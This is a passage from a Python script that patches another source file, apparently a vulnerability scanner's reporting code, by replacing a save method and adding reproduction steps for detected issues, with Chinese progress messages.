            elif "Information Disclosure" in vtype or "Stack Trace" in vtype:'''

    return content.replace(marker, new_section)

def main():
    print("读取文件...")
    content = read_file()
    original_len = len(content)

    print("补丁1: 替换 _save_vuln_scan_scripts 方法...")
    content = patch_save_method(content)

    print("补丁2: 添加逆向探测复现步骤...")
    content = patch_exploit_steps(content)

    if len(content) != original_len:
        print("文件内容已修改，写入文件...")
        write_file(content)
        print(f"完成! 文件大小变化: {original_len} -> {len(content)} bytes")
    else:
        print("警告: 文件内容未发生变化")

if __name__ == "__main__":
    main()
